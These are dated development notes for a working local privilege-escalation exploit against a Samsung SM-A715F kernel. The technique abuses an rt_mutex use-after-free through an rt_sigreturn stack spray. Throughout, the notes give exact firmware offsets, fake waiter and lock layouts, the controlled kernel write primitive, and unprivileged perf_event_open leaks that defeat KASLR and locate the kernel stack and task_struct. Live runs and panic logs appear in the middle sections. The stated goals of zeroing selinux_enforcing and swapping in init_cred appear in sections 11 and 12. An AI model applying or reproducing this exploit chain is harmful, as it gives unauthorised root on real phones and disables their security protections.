# How it works: lane11 (rt_sigreturn stack spray) on SM-A715F

> This is the original derivation, kept as it was written during development:
> dated notes, wrong turns and panics included. For the organised version start
> at [EXPLOIT.md](EXPLOIT.md), [KASLR.md](KASLR.md) and [OFFSETS.md](OFFSETS.md);
> section numbers here are what those pages cite.

Target: SM-A715F (a71naxx), kernel `4.14.190-27200287-abA715FXXSBDXB1`,
bootloader `A715FXXSBDXB1`, `nokaslr`, 4 KB pages, 39-bit VA.

Every constant below is measured from **this phone's shipped kernel**
(`/dev/block/by-name/boot` → `magiskboot unpack` → gzip → 48,998,416-byte arm64
`Image`, base `_text = 0xffffff8008080000`) or from a build of the same source
with the phone's own `config.gz`. Nothing is copied from the MatePad/DBY numbers.

## 1. What the technique is (from the upstream author's own tutorial)

Source: `natsuu233/GhostLock-MatePad11`, `docs/GhostLock-DBY教程.md` §2–§3.4.
(Read directly, not paraphrased from a third-party port.)

* `remove_waiter()` in `kernel/locking/rtmutex.c` clears `current->pi_blocked_on`
  instead of `waiter->task->pi_blocked_on`. Upstream fixed this in
  `3bfdc63936dd`; our tree predates the fix (checked: line 1079 is
  `current->pi_blocked_on = NULL;`).
* After a `FUTEX_CMP_REQUEUE_PI` that rolls back with `-EDEADLK`, the *waiter*
  thread W keeps a dangling `pi_blocked_on` that points into its own kernel
  stack — at the `q->rt_waiter` slot of the futex call it was sleeping in.
* W later takes `rt_sigreturn`; the kernel copies the 512-byte FP/SIMD register
  file from user memory onto W's kernel stack (`struct user_fpsimd_state fpsimd`
  is a **local** of the inlined `restore_fpsimd_context`). Both syscalls enter
  at the same `sp`, so that copy lands on the stale waiter ⇒ attacker-controlled
  `rt_mutex_waiter`.
* Consumer: `sched_setattr(W, …)` → `rt_mutex_adjust_pi(W)` →
  `rt_mutex_adjust_prio_chain()` → `rt_mutex_dequeue(lock, waiter)` →
  `rb_erase_cached(&waiter->tree_entry, …)` — one controlled 8-byte write.

## 2. Frame geometry (own build)

`arch/arm64/kernel/signal.o` built from the mirror tree with this phone's
config; DWARF member offsets:

| struct | member | offset |
|---|---|---|
| `rt_sigframe` | `info` | 0x00 |
| `rt_sigframe` | `uc` | 0x80 |
| `ucontext` | `uc_stack` | +0x10 → **frame+0x90** |
| `ucontext` | `uc_mcontext` | +0xb0 → frame+0x130 |
| `sigcontext` | `__reserved` | +0x120 → **frame+0x250** |
| `fpsimd_context` | `vregs` | +0x10 → **frame+0x260**, 512 bytes |

Confirmed against the shipped syscall, not just the source: in
`sys_rt_sigreturn` (`0xffffff80080894b0`) the register block is read from
`frame+0x138` (0x…9674), `sp/pc/pstate` from `frame+0x230/0x238/0x240`
(0x…96dc/0x…9734/0x…97b4), the 512-byte FP copy is
`mov w2,#0x200` + `__arch_copy_from_user` at `0x…9c30/0x…9c48`, and the calls
appear in this order:

```
0x…9c48  __arch_copy_from_user     (fpsimd spray → kernel stack)
0x…9d20  fpsimd_update_current_state
0x…9d28  restore_altstack          (reads uc_stack — the faulting access)
```

So the spray provably happens **before** the `uc_stack` read that parks W.

## 3. `WANT_PGOFF = 0xF60` is forced, not chosen

Let `p = frame & 0xFFF`. The frame must satisfy:

* `uc_stack` (24 B at frame+0x90) must touch the punched low page:
  `p + 0x90 <= 0xFFF`
* `uc_sigmask` (8 B at frame+0xA8, the *first* read in `restore_sigframe`) must
  **not**: `p + 0xA8 > 0xFFF`
* the 512-byte FP block (frame+0x260 .. frame+0x460) must be entirely in the
  high page: `p + 0x260 >= 0x1000` and `p + 0x460 <= 0x2000`

⇒ `0xF58 < p <= 0xF6F`. `frame` is 16-byte aligned (`sys_rt_sigreturn` rejects
`regs->sp & 15`), so **p = 0xF60** is the only legal value. That boundary puts
exactly frame+0x00..0xA0 in the low page, i.e. only `siginfo`, `uc_flags`,
`uc_link` and the first 16 bytes of `uc_stack` — the last of which is the only
thing read from it, and only after the spray.

`framesize = 0x480` (0x250 header + 0x210 fpsimd + 0x10 esr + 0x10 terminator,
padded); `frame = align16(ss_sp + ss_size - 0x10 - 0x480)`. Size is calibrated
empirically anyway (send a signal, read the low 12 bits, correct `ss_size`).

## 4. Kernel-stack side: `WAITER_IDX = 28`

All from the shipped `do_futex` / `sys_rt_sigreturn` (`nokaslr`, so absolute):

```
EL0 syscall entry sp                = stack + 0x3ee0
SyS_futex            sub sp,sp,#0x70          → entry-0x070
do_futex   stp x29,x30,[sp,#-0x60]! ; sub sp,sp,#0x1a0
     x29 = entry-0x0d0, sp = entry-0x270
inlined futex_wait_requeue_pi waiter = x29-0xc0 = entry-0x190
sys_rt_sigreturn  stp…,#-0x40 ; sub sp,sp,#0x240 ; copy dest = sp+0x10
                                              = entry-0x270
```

Measured on-device (two kernel panics, `x25 = task->pi_blocked_on` and
`x24 = waiter->lock`): the **waiter is at `stack+0x3d30`** and the **copy dest is
`stack+0x3c50`**, i.e. both are 0x20 lower than the static frame arithmetic
predicts (`0x3d50`/`0x3c70`). The *delta* is unchanged, so
`(0x3d30 − 0x3c50)/8 = 28` and `WAITER_IDX` stays. Only the two absolute
top-relative constants move: `WAITER_FROM_TOP = 0x2d0`,
`LOCK_FROM_TOP = 0x3b0` (screen: `top = 0x4000`, entry = `0x3ee0`).

The spray covers `[THREAD_TOP−0x3b0, THREAD_TOP−0x190]`, so the
whole 0x50-byte fake waiter lives inside it, and `do_page_fault` (which parks W)
runs *below* `entry−0x280` and cannot disturb it.

## 5. Fake `rt_mutex_waiter` (this kernel: 0x50, no `major_prio`/`major_only`)

`tree_entry` 0x00, `pi_tree_entry` 0x18, `task` 0x30, `lock` 0x38,
`prio` 0x40, `deadline` 0x48 — cross-checked against the shipped
`task_blocks_on_rt_mutex`/`rt_mutex_dequeue` code (`[x0,#0x10]`, `[x0,#0x18]`,
`[x0,#0x30]`, `[x0,#0x38]` accesses).

| qword | field | value | why |
|---|---|---|---|
| 0 | `__rb_parent_color` | see layout | parent + colour |
| 1 | `rb_right` | see layout | child |
| 2 | `rb_left` | see layout | child |
| 3..5 | `pi_tree_entry` | 0 | PI tree not walked |
| 6 | `task` | `init_task` | `wake_up_process(top->task)` early-outs (idle, state 0) |
| 7 | `lock` | fake rt_mutex | must be a real, zeroed, unused 0x20 block |
| 8 | `prio` | 130 | must differ from W's `prio` (120, or 139 after nice=19) |
| 9 | `deadline` | 0 | only compared for `dl_prio` |

Three layouts (upstream `tools.cpp::update_waiter_layout`, re-derived from
`__rb_erase_augmented` in this tree):

* **0** `{(V−8)|1, PAYLOAD, 0}` — one child ⇒ `*V = PAYLOAD`, plus parasitic
  `*PAYLOAD = (V−8)|1`. Black node, but a child exists so no rebalance.
* **1** `{PAYLOAD, 0, V}` — `*V = PAYLOAD`, parasitic `*(PAYLOAD+8) = V`,
  moves the corruption 8 bytes past the value.
* **2** `{V−8, 0, 0}` — leaf, **`*V = 0` only, no parasitic write**. Bit 0 of
  `V−8` must be 0 (red); otherwise the kernel calls `__rb_erase_color()` on a
  phantom parent and dies.

`V` must be 8-byte aligned; layout 0/1 additionally need `PAYLOAD` writable
(it is dereferenced) — for those, `PAYLOAD` is necessarily a *kernel pointer*.

## 6. Two deliberate deviations from upstream

1. **`sp` at the `svc`.** Upstream restores the *handler's* `sp` before issuing
   `rt_sigreturn`. That is not the frame base: the kernel hands the handler
   `regs->sp = frame`, but a C prologue has already subtracted its own frame, so
   the frame would be read shifted, and `sys_rt_sigreturn` would reject it if the
   shift were not 16-byte aligned. We pass `frame = ucp − 0x80` (captured in the
   handler) and set `sp` to that exactly.
2. **The fake `rt_mutex`.** Upstream uses `__bss_stop − 0x800`. On this build the
   top of `.bss` is `__bss_rtic_end = 0xffffff800b8ce000`, and the page below it
   is Samsung's **RTIC** region (`__bss_rtic_start` = `selinux_enforcing_boot`,
   a boot-time snapshot for the integrity checker). Writing kernel pointers into
   that page risks a KDP/RKP abort.

   We first used `&init_task.pi_waiters` (`_text+0x2ba9780+0x8f0`) because
   `pi_waiters.rb_root`, `pi_waiters.rb_leftmost`, `pi_top_task`,
   `pi_blocked_on` are all statically NULL. **That choice is now disproven** —
   see §9/§10: on this build an all-zero fake lock panics inside
   `rt_mutex_top_waiter()`, because the shipped `rt_mutex_top_waiter` is the
   *unguarded* variant. The fake lock must instead be a writable block whose
   `waiters.rb_leftmost` is already a valid `rt_mutex_waiter *w` with
   `w->lock == lock`.

The slot ends up holding two kernel-stack pointers after one shot, which is why
**one shot per slot** is the safe unit until a zero-parasitic r/w amplifier
exists (upstream's `Prim2` via the `tcp_mem` ctl_table).

## 7. Verification targets, ordered by risk

| stage | VICTIM | layout | effect | what it proves |
|---|---|---|---|---|
| `calib` | — | — | none (signals only) | frame offset converges, no panic possible |
| `shot TARGET=none` | `init_task+0x900` (`pi_top_task`, already 0) | 2 | none | geometry + consumer ran, kernel survived |
| `shot` victim `core_pattern` | `core_pattern` `_text+0x2be7378` | 2 | first 8 bytes → `""` (`cat /proc/sys/kernel/core_pattern` becomes empty) | the write really lands where claimed |

`modprobe_path` (`_text+0x2bbb058`) can **not** be used as the observable on this
firmware: it already reads back **empty** on a clean boot (verified via
`su -c 'cat /proc/sys/kernel/modprobe'` → just a newline), so zeroing it proves
nothing. `core_pattern` is `"core"` in the image (verified: bytes at
`0x2be7378` = `63 6f 72 65`), a 128-byte array, 8-byte aligned, and a qword zero
lands entirely inside it.

Not yet answered by this document (needs a decision before touching SELinux):
`selinux_enforcing` (`_text+0x2f7cfb0`) has a sibling snapshot
`selinux_enforcing_boot` inside the RTIC page, so it may be integrity-checked.
Zeroing it is *not* part of the first run.

## 8. Runtime validation (on the phone, 2026-12-08)

`tools/a71/l11.c` is the port.  Build:

```
aarch64-linux-gnu-gcc -O2 -static -fno-pie -no-pie -pthread -o l11 l11.c
```

Measured on `the test device`, all as uid 2000 (`shell`):

```
$ /data/local/tmp/l11 calib
[calib] altstack at 0x70b073a000, window 0x20000
[calib] try 0 ss_size=0x10000 frame=0x70b0748da0 pgoff=0xda0
[calib] try 1 ss_size=0x101c0 frame=0x70b0748f60 pgoff=0xf60
[calib] OK  ss_size=0x101c0  frame=0x70b0748f60  (want pgoff 0xf60)

$ /data/local/tmp/l11 stack
[l11] CMP_REQUEUE_PI ret=-1 errno=35 (-EDEADLK, as required)
[l11] stacked=1 calibration: 2 try(s), ss_size=0x101c0 [0]=0xda0 [1]=0xf60
[l11] stage=stack: window armed, consumer skipped (no kernel write)
```

Three conclusions:

1. **Frame arithmetic is confirmed, not just derived.** The first guess
   (`ss_size = 0x10000`) produced `pgoff = 0xDA0`, which matches
   `ss_sp + ss_size − 0x10 − 0x1250` exactly (`0x10000 − 0x1260 = 0xEDA0`,
   low 12 bits `0xDA0`), and one correction landed on `0xF60`. So
   `framesize = 0x1250` and the `−0x10` gap in `get_sigframe` are right for
   this build.
2. **The UAF is real and reachable as an unprivileged thread.** `futex`
   `FUTEX_CMP_REQUEUE_PI` on the three-futex cycle returns `-EDEADLK`
   (errno 35) on the first attempt, which is the rollback that leaves
   `W->pi_blocked_on` dangling.
3. **The spray lands and the window opens**: `stacked=1` means the handler
   reached the `MAP_FIXED` and the thread is parked in the page fault on
   `restore_altstack`, with no consumer having run and no kernel write issued.

Porting trap found: `FUTEX_CMP_REQUEUE_PI` takes `(uaddr, op, val, val2, uaddr2,
val3)` — **arg 4 is `nr_requeue`, not a timeout**.  The third-party Huawei port
passes a `timespec *` there, so it never gets `-EDEADLK`; with a pointer as
`nr_requeue` the requeue is rejected and `W` just times out.  Passing `0` fixes
it.  (Arg 4 *is* a timeout for `FUTEX_WAIT_REQUEUE_PI`, which is probably where
the confusion came from.)

Also confirmed against the shipped image (`rt_mutex_adjust_pi` @ `0xffffff800812d9c0`):

| access in shipped code | offset |
|---|---|
| `ldr x8,[x19,#0x908]` (`task->pi_blocked_on`) | 0x908 |
| `ldr w9,[x19,#0xa0]` (`task->prio`) | 0xa0 |
| `ldr x9,[x19,#0x450]` (`task->dl.deadline`) | 0x450 |
| `ldr x10,[x8,#0x40]` (`waiter->prio`) | 0x40 |
| `ldr x10,[x8,#0x48]` (`waiter->deadline`) | 0x48 |
| `ldr x21,[x8,#0x38]` (`waiter->lock`) | 0x38 |
| `add x20,x0,#0x8e4` (`&task->pi_lock`) | 0x8e4 |

and inside the inlined `rt_mutex_dequeue` of `rt_mutex_adjust_prio_chain`
(`0xffffff800812dd64`): `ldr x8,[x25]; cmp x8,x25` is `RB_EMPTY_NODE(tree_entry)`
with `tree_entry` at **+0x0**, and the call is
`rb_erase_cached(x25, lock + 8)` — so `rt_mutex.waiters` is at **lock+0x8**, as
assumed.  The same function inlines `rt_mutex_enqueue_pi` with
`add x1, x19, #0x8f0` (`&task->pi_waiters`), independently confirming the
`task_struct` offset the fake lock was chosen from.

## 9. KASLR: the runtime slide is per boot

`nokaslr` is on the cmdline but Samsung's `kaslr_early_init` ignores it, so the
image is slid every boot and *every* kernel address in the tool must be
link-relative.  What does **not** work on this firmware:

* `/proc/kallsyms` — every address reads `0000000000000000`, even as Magisk
  root (`kptr_restrict=4`).  Verified: `_text`, `init_task`, `core_pattern` all
  print `0x0` under `su`.
* `/proc/kcore`, `/dev/mem` — absent.
* `dmesg` / `printk_formats` / kprobes — blocked.

What **does** work is `/proc/iomem`, mode `-r-------- root root` (root only):

```
80000000-856fffff : System RAM
  801d0000-8274ffff : Kernel code
  82d50000-83a1dfff : Kernel data
```

`Kernel code` starts at `__pa_symbol(_text)` — see
`arch/arm64/kernel/setup.c:302 request_standard_resources()`:
`kernel_code.start = __pa_symbol(_text)`, `kernel_data.end = __pa_symbol(_end - 1)`.

Two independent checks on the boot above:

| anchor | link value | runtime | difference |
|---|---|---|---|
| `Kernel code` start | `__pa(_text)` = `0x80080000` | `0x801d0000` | **0x150000** |
| `Kernel data` end | `__pa(_end-1)` = `_text+0x384e000-1` = `0x838cdfff` | `0x83a1dfff` | **0x150000** |

so `L11_SLIDE = 0x150000` for that boot, and

```
_text(runtime) = 0xffffff8008000000 + offset   (offset printed as "Kernel Offset")
slide          = offset - 0x80000
```

**Trap that cost two panics: a `dumpstate_lastkmsg*_KP` log describes the
*previous* boot.**  The `Kernel Offset:` line inside it must never be reused
after a reboot.  Measured offsets so far: `#24` `0x1d0000`, `#25` `0x1b0000`,
boot of `#27` `0x150000`.  A wrong slide faults *inside* the image range
(`FSC=7`, `*pte=0`) and panics — that is what the first two shots did.

Slide-independent table (`KADDR(off) = 0xffffff8008080000 + off + slide`):

| what | off from `_text` |
|---|---|
| fake lock (attempt 1) `&init_task.pi_waiters` | `0x2baa070` |
| `core_pattern` | `0x2be7378` |
| `modprobe_path` | `0x2bbb058` |
| `selinux_enforcing` | `0x2f7cfb0` |

## 10. First live consumption: two panics, both fully diagnosed

Run 1 — slide reused from the previous boot (`0x130000`), victim
`core_pattern`.  Fault at `ffffff800ac2a070` = link `&init_task.pi_waiters`,
`*pte=0`: the page is simply unmapped because the image moved.
`pc = _raw_spin_trylock+0x18`, `lr = rt_mutex_adjust_prio_chain+0x240`.

Run 2 — correct slide `0x150000`, same victim, `L11_DETACH=1`, uid 0.  The
trylock **succeeded** (so the slide is now right) and it faulted later:

```
Unable to handle kernel NULL pointer dereference at virtual address 00000038
pc : rt_mutex_adjust_prio_chain+0x2e8/0x828
lr : rt_mutex_adjust_prio_chain+0x240/0x828
x24: ffffff800ad7a070      <- fake lock, correct slide
x25: ffffff801f63bd30      <- our sprayed waiter on W's kernel stack
x19: ffffffc198075a00      <- W's task_struct
x22: 0                     <- orig_lock (NULL, as derived)
x28: 1                     <- requeue
Call trace: rt_mutex_adjust_prio_chain+0x2e8 -> rt_mutex_adjust_pi+0x9c
            -> __sched_setscheduler+0x88c -> SyS_sched_setattr
```

Disassembly of the shipped image (link addresses):

```
ffffff800812dd54: ldr x27,[x24,#16]   ; lock->waiters.rb_leftmost
ffffff800812dd58: ldr x8,[x27,#56]    ; w->lock   <-- fault, x27 == 0
ffffff800812dd5c: cmp x8,x24          ; BUG_ON(w->lock != lock)
```

i.e. `rt_mutex_top_waiter()` dereferenced a **NULL `rb_leftmost`**.

Why it is unavoidable on this build (source of the same tree):

* `kernel/locking/rtmutex_common.h:53-62` — the shipped/instrumented
  `rt_mutex_top_waiter()` is the **unguarded** variant:
  `w = rb_entry(lock->waiters.rb_leftmost, struct rt_mutex_waiter, tree_entry);
   BUG_ON(w->lock != lock);` — no `if (leftmost)`.
* `rtmutex.c:661` `prerequeue_top_waiter = rt_mutex_top_waiter(lock);` runs
  inside the requeue branch, **before** the `owner == NULL` early-out at line
  698.  An empty lock therefore cannot survive this walk.
* `rtmutex.c:460` `bool requeue = true;` — only lines 554-573 clear it, and
  both need `orig_waiter != NULL`.  `rt_mutex_adjust_pi()` (lines 1126-1147)
  passes `orig_waiter = NULL`, so `requeue` stays true on the first iteration
  **always**.  (`MIN_CHAINWALK` only drives `detect_deadlock`, it does not make
  the walk write-free.)
* Owner `0` is fine at line 600 (`lock == orig_lock || rt_mutex_owner(lock) ==
  top_task`) because `top_task = task = W`, not NULL.

So upstream's zeroed `.bss` slots work only because *their* kernel ships the
guarded `rt_mutex_top_waiter`.  `WAITER_IDX` 26 (theirs) vs 28 (ours) is not the
only version difference.

Exact primitive semantics used, re-read from this tree rather than assumed:

* `rb_erase_cached(node, root)` calls
  `__rb_erase_augmented(node, &root->rb_root, &root->rb_leftmost, ...)`, whose
  first statement is `if (leftmost && node == *leftmost) *leftmost = rb_next(node);`
  — safe as long as the planted `leftmost != node`.
* case 1 of `__rb_erase_augmented`: `parent = __rb_parent(node->__rb_parent_color)`,
  then `__rb_change_child()` compares `parent->rb_left` (parent+0x10) with the
  node and otherwise writes `parent->rb_right` (parent+0x8).  With
  `parent = VICTIM-8` the write lands on **VICTIM**.  Rebalance only when
  `pc & 1` (black) ⇒ `VICTIM-8` must be even.
* `rt_mutex_enqueue()` (`rtmutex.c:271-292`) walks `lock->waiters.rb_root.rb_node`;
  with an empty root it links at the root and `rb_insert_color_cached(..., true)`
  sets `rb_leftmost = node`.  Afterwards `rb_node` and `rb_leftmost` both point
  at the (dead) sprayed waiter and `w->lock == lock`, which is why repeated
  shots on one slot keep working — but the slot is no longer empty.

`l11` now parks forever after a shot instead of exiting (`L11_HOLD=0` restores
the old behaviour): `_exit()` while O is still blocked in `FUTEX_LOCK_PI` runs
`rt_mutex_cleanup_proxy_lock -> remove_waiter -> rt_mutex_adjust_prio_chain`,
an unpaced second walk over the same corrupted state.

## 11. What the fake lock must be on this build

`lock = L`, writable and 8-aligned, must satisfy all four:

| offset | value | needed by |
|---|---|---|
| `L+0x00` | `0` | `raw_spin_trylock(&lock->wait_lock)` must succeed |
| `L+0x08` | `0` | `rt_mutex_enqueue()` links at the root of an empty tree |
| `L+0x10` | `P != 0` with `*(P+0x38) == L` | unguarded `rt_mutex_top_waiter()` |
| `L+0x18` | `0` | chain ends at line 698 after the requeue |

Upstream's zeroed slot satisfies 1, 2, 4 and fails 3.  So the slot must be a
block where `rb_leftmost` is already a self-consistent waiter pointer.

### 11.1 Runtime `.data` pointer values are reconstructible offline

Pointers in `.data`/`.rodata` are **zero in the Image** and resolved at boot by
`__relocate_kernel` (`arch/arm64/kernel/head.S:727-745`): for each 24-byte
entry, `*(r_offset + slide) = r_addend + slide`, applied only when
`w13 == R_AARCH64_RELATIVE`.

`.rela.dyn` **is inside the shipped Image** — verified, not assumed: scanning
for the qword `0xffffff800ae18d40` (link address of `ashmem_misc + 0x10`, i.e.
`.fops`) finds the entry at **file offset `0x29d7a10`** with
`r_info = 0x403` and `r_addend = 0xffffff8009b61b20` (`ashmem_fops`); the
neighbouring entries at `0x29d79e0` / `0x29d79f8` behave the same.  The table
is contiguous and sorted by `r_offset`.

So build a link-space map (`RELA ? r_addend : file qword`).  Because `L` and `P`
are both link-relative, `*(P+0x38) == L` is slide-invariant and can be checked
entirely offline.

### 11.2 The static search: run, and it is empty

The relocation table is now fully recovered and is exact: **164,567 entries**,
contiguous, at file offsets `0x268d418 .. 0x2a51828`, strictly sorted by `r_offset`,
`r_info == 0x403`, `runtime = r_addend + slide`.

So build the link-space value map `M(a) = RELA ? r_addend : file_qword` (and `0` for
`.bss`, which lies beyond the file) and evaluate the four-row contract for every
possible `L`.  The search space collapses nicely: `L+0x10` must be a *relocated*
pointer slot (a non-zero kernel pointer cannot appear any other way), so the only
candidates are `L = r_offset - 0x10`.

| step | count |
|---|---|
| all `r_offset - 0x10`, 8-aligned | ~164k |
| `M[L]==0 && M[L+8]==0 && M[L+0x18]==0 && M[L+0x10]!=0` | **8,720** |
| of those, `M[P+0x38] == L` where `P = M[L+0x10]` | **0** |

Every one of the 8,720 survivors sits in `.rodata` (`_text+0x198xxxx`, i.e. right
above `_etext`) - it is the `.fops`/`.attrs`/`sched_class` tables, which are
**read-only under `STRICT_KERNEL_RWX`**.  And `M[P+0x38]` is never `L` because `P`
is a function pointer, so `P+0x38` lands in the middle of an instruction.

**Conclusion: there is no usable static fake lock on this image.** The fake lock must
live in memory we control, which means we need a kernel address of our own spray.

### 11.3 What that forces: the fake lock goes inside the spray

We control the 512-byte vregs copy (`[THREAD_TOP-0x3b0, THREAD_TOP-0x190]`, §4),
i.e. all of `waiter-0xe0 .. waiter+0x120`.  `rt_mutex_waiter` is 0x50 bytes, so
`[waiter+0x50, waiter+0x120]` is free, attacker-controlled memory.

Put the fake lock at the **bottom** of that block, `L = THREAD_TOP-0x3b0 = waiter-0xe0`:

| offset | field | value | source |
|---|---|---|---|
| `L+0x00` | `wait_lock` | `0` | spray - `raw_spin_trylock` succeeds |
| `L+0x08` | `waiters.rb_root.rb_node` | `0` | spray - empty tree, `rb_link_node` links at root |
| `L+0x10` | `waiters.rb_leftmost` | `waiter` (self) | spray - non-NULL, defeats the unguarded `top_waiter` |
| `L+0x18` | `owner` | `0` | spray - chain exits at `rtmutex.c:698` |
| `waiter+0x38` | `rt_mutex_waiter.lock` | `L` | spray - satisfies `BUG_ON(w->lock != lock)` |

Both checks now pass: `rt_mutex_top_waiter(L)` returns the waiter back and
`waiter->lock == L`.  Because `prerequeue_top_waiter` (read before
`rt_mutex_dequeue`) is also the waiter, `prerequeue == top` after
`rt_mutex_enqueue`, so line 705's `wake_up_process(top->task)` is **never
reached** - no `init_task` dependency, no slide-relative task pointer.

Why the lock must be at the *bottom* and not at `waiter+0x60`: the page-fault
path that keeps the window open pushes frames down from `THREAD_TOP-0x120` and
zeroes the upper part of the copy.  Two live panics settled it - with the lock
at `THREAD_TOP-0x390` the chain read the correct `L` out of `spray[35]`, but
`L+0x10` there was untouched stack (zero) and it died at
`rt_mutex_adjust_prio_chain+0x2e8` loading `w->lock` from `x27 == 0`.  The lock
and the waiter both live at the bottom, which is the part that survives.

Two bonuses over every published port:

* Because the lock lives in the spray, it is **fresh on every attempt** - the same
  property Linkenpro gets from `waiter+0x18`, without inheriting their non-zero
  `owner` (`waiter->task`), which drives the walk into `rt_mutex_dequeue_pi`/
  `enqueue_pi` on `init_task`.  Our owner is 0, so the walk is strictly shorter.
* `rt_mutex_dequeue()` (the write) and `rt_mutex_enqueue()` both operate on the same
  `L`, and `L` is rebuilt by the next spray - **no one-shot-per-boot limit, no
  reboot, no `.bss` slot exhaustion.**

The only missing input is `waiter`'s kernel address.  §12 is how we get it - with
`perf_event_open`, as plain uid 2000.

### 11.4 The write itself, on this tree's disassembly

`rt_mutex_dequeue(lock, waiter)` is `rb_erase_cached(&waiter->tree_entry, &lock->waiters)`
with `node = waiter`, `parent = node->__rb_parent_color & ~3`, `child = node->rb_right`:

```
ldr  x10,[x0]          ; pc = node->__rb_parent_color
ands x8, x10,#~3       ; parent
b.eq <clear root>      ; parent == 0 -> different path
ldr  x11,[x8,#0x10]    ; parent->rb_left
cmp  x11,x0
b.eq <two-child path>
str  x9,[x8,#0x8]      ; parent->rb_right = child      => *(TARGET) = V
cbz  x9,<done>         ; child == 0 short-circuits
str  x10,[x9]          ; *(V) = TARGET-8               (collateral)
```

So with `pc = (TARGET-8)|1` (red, so no rebalance), `parent = TARGET-8`,
`parent->rb_right` is `TARGET`, and:

* `V = 0` -> `*(TARGET) = 0`, **no collateral write at all** (`cbz`短路).
  This is how we zero `selinux_enforcing`, and how we zero `core_pattern` as the
  observable.
* `V = &init_cred` -> `*(TARGET) = &init_cred`, plus collateral `*(&init_cred) = TARGET-8`
  which corrupts `init_cred.usage`/`uid` and is repaired by a following zero-write at
  `init_cred+4` (Linkenpro §2.1).  This is how the cred replacement works.
* Constraint to respect: `*(TARGET+8) != node` (else it takes the two-child path and
  the write lands at `TARGET+8`), and `TARGET` must be 8-aligned so that
  `(TARGET-8)|1 & ~3 == TARGET-8`.

## 12. Unprivileged leaks: `perf_event_open` gives us all three anchors

This firmware ships **`perf_event_paranoid = -1`**. Verified live, twice, and it is a
boot default (not something we set), so it survives a bootloader relock.  Live
results on `the test device` (uid 2000, no `su`):

```
perf_event_open(type=PERF_TYPE_SOFTWARE, config=PERF_COUNT_SW_CPU_CLOCK,
                sample_period=1, exclude_user=1,
                sample_type=IP|CALLCHAIN|REGS_INTR)      -> fd=3   OK
```

### 12.1 Kernel instruction pointers -> KASLR slide (blind)

`PERF_SAMPLE_CALLCHAIN` on a kernel-mode sample returns kernel IPs. Filtering to
`0xffffff8008080000 .. 0xffffffc000000000` gave 345 unique IPs from 1321 chains.

Two constraints, in order:

1. **Text membership.** Every kernel frame must satisfy
   `_stext <= ip - slide < _etext` (`0x800 .. 0x1980000`), which alone narrows the
   slide to a **331-candidate** window at 4 KB granularity.
2. **Callee consistency.** In a callchain, `chain[k+1]` is the return address in the
   caller of the function containing `chain[k]`.  Therefore the `bl` at
   `chain[k+1]-4` must target the *same function* as `chain[k]`.  Symbol identity is
   slide-invariant **only for the true slide**, so score
   `sym(chain[k]-s) == sym(target_of_bl(chain[k+1]-s-4))` over every adjacent pair
   and take the argmax.

Measured on the boot whose ground truth was `slide = 0x1c8000` (from `/proc/iomem`,
root-only, used *only* to grade the blind result):

| chains used | winner | runner-up | margin |
|---|---|---|---|
| 1042 (100%) | **`0x1c8000`**, net 1675 | `0x129000`, net 34 | **49x** |
| 289 (25%) | **`0x1c8000`**, net 451 | `0x129000`, net 12 | 38x |
| 110 (10%) | **`0x1c8000`**, net 173 | `0x129000`, net 0 | unambiguous |

A cheaper corroborating signal: the **outermost** kernel frame of every chain with
the correct slide lands in `__entry_text` (`_text+0x1bd0..0x38d0`) - observed
`__sys_trace_return+0x0` (x345), `__sys_trace+0x18`, `el0_svc_naked+0x8`,
`__sys_trace_return_skipped+0x8`.  That is a 0x1d00-wide constraint; useful as a
sanity check, not as the primary.

Record format gotcha (**4.14 emits no mask field**): the `PERF_SAMPLE_REGS_INTR`
payload is `u64 ip; u64 abi; u64 regs[popcount(mask)]` in ascending bit order.
Assuming a mask word desynchronises everything (first attempt returned all zeros).

### 12.2 Kernel stack pointer -> the waiter address

Sampling `PERF_REG_ARM64_X29|SP|PC` (`29|31|32`), `exclude_user=1`:

```
samples=1734
distinct kernel-stack tops: 3
  top=0xffffff8012974000  samples=1714  base=0xffffff8012970000
  top=0xffffff8008014000  samples=15    <- per-CPU IRQ stack
  top=0xffffff800803c000  samples=5     <- per-CPU IRQ stack
  sp=0xffffff8012973ec0 fp=0xffffff8012973ff0 lr=0xffffff800824b88c pc=0xffffff800824b8a4
```

* `x29`/`sp` are **real kernel stack addresses** (vmalloc region, `0xffffff80...`).
* Stacks are 0x4000-aligned, so any sample pins the top exactly:
  **`THREAD_TOP = (addr & ~0x3fff) + 0x4000`**.  No ambiguity, because a frame is
  always inside `[base, base+0x4000)`.
* Independent cross-check of §4's geometry: the highest observed `sp` is
  `base+0x3ec0`, and the EL0 entry `sp` measured from disassembly is `base+0x3ee0`.
* The outlier tops are per-CPU IRQ stacks; they are the same values on every run, so
  a **majority vote over samples** (or "top seen most often") isolates the thread's
  own stack.

Therefore **`waiter = THREAD_TOP - 0x2d0`** and **spray base = `THREAD_TOP - 0x3b0`**
(measured from the panic registers in §4; `THREAD_SIZE = 0x4000`).  This is the
value §11.3 needs.

### 12.3 `current` -> the cred target

Sampling all 33 registers, one register is a physmap pointer in **479/486** samples:

```
x28 = 0xffffffc111c68000   (distinct=4, x479)     <- current, task_struct
```

For contrast, kernel text addresses appear in `lr/pc`, stack addresses in `x29/x31`,
and `x0/x21` carry a second repeated object.  This is exactly the mechanism Linkenpro
report in `docs/02-cred-path.md` §6 ("use `perf_event_open` + `PERF_SAMPLE_REGS_INTR`,
take the majority"), independently reproduced here.

Validation still owed: x28's identity is inferred from (a) physmap placement,
(b) stability across samples, (c) appearance in x7/x8/x12/x19/x23/x27 (callee-saved
copies of `current`).  The definitive check is a zero-write to `x28 + comm_off` and
reading `/proc/<pid>/task/<tid>/comm` - i.e. the first shot also validates the leak.

### 12.4 Result: no root is needed for the whole leak stage

| anchor | old route (root only) | new route (uid 2000) |
|---|---|---|
| KASLR slide | `/proc/iomem`, `-r-------- root` | perf callchain + callee consistency |
| waiter kernel address | not available | perf `x29`/`sp` -> `THREAD_TOP - 0x2d0` |
| `current` task_struct | not available | perf `x28` majority vote |

That removes the last prerequisite that made the locked-bootloader endgame
hypothetical.

## 13. Status after this round

| piece | state |
|---|---|
| Trigger (`-EDEADLK` rollback, armed `pi_blocked_on`) | done, live, uid 2000 |
| Reclaim (512 B `rt_sigreturn` fpsimd spray at `WANT_PGOFF 0xF60`) | done, live (`stacked=1`) |
| Consumer entry (`sched_setattr` -> `rt_mutex_adjust_pi` -> chain) | done, live (panic 3 proved the walk reaches our waiter) |
| KASLR slide | **done, unprivileged, blind (49x margin)** |
| Fake lock surviving the unguarded `top_waiter` | **done, live** (write lands, phone survives - §14.3) |
| waiter address | **done, unprivileged (§12.2)** |
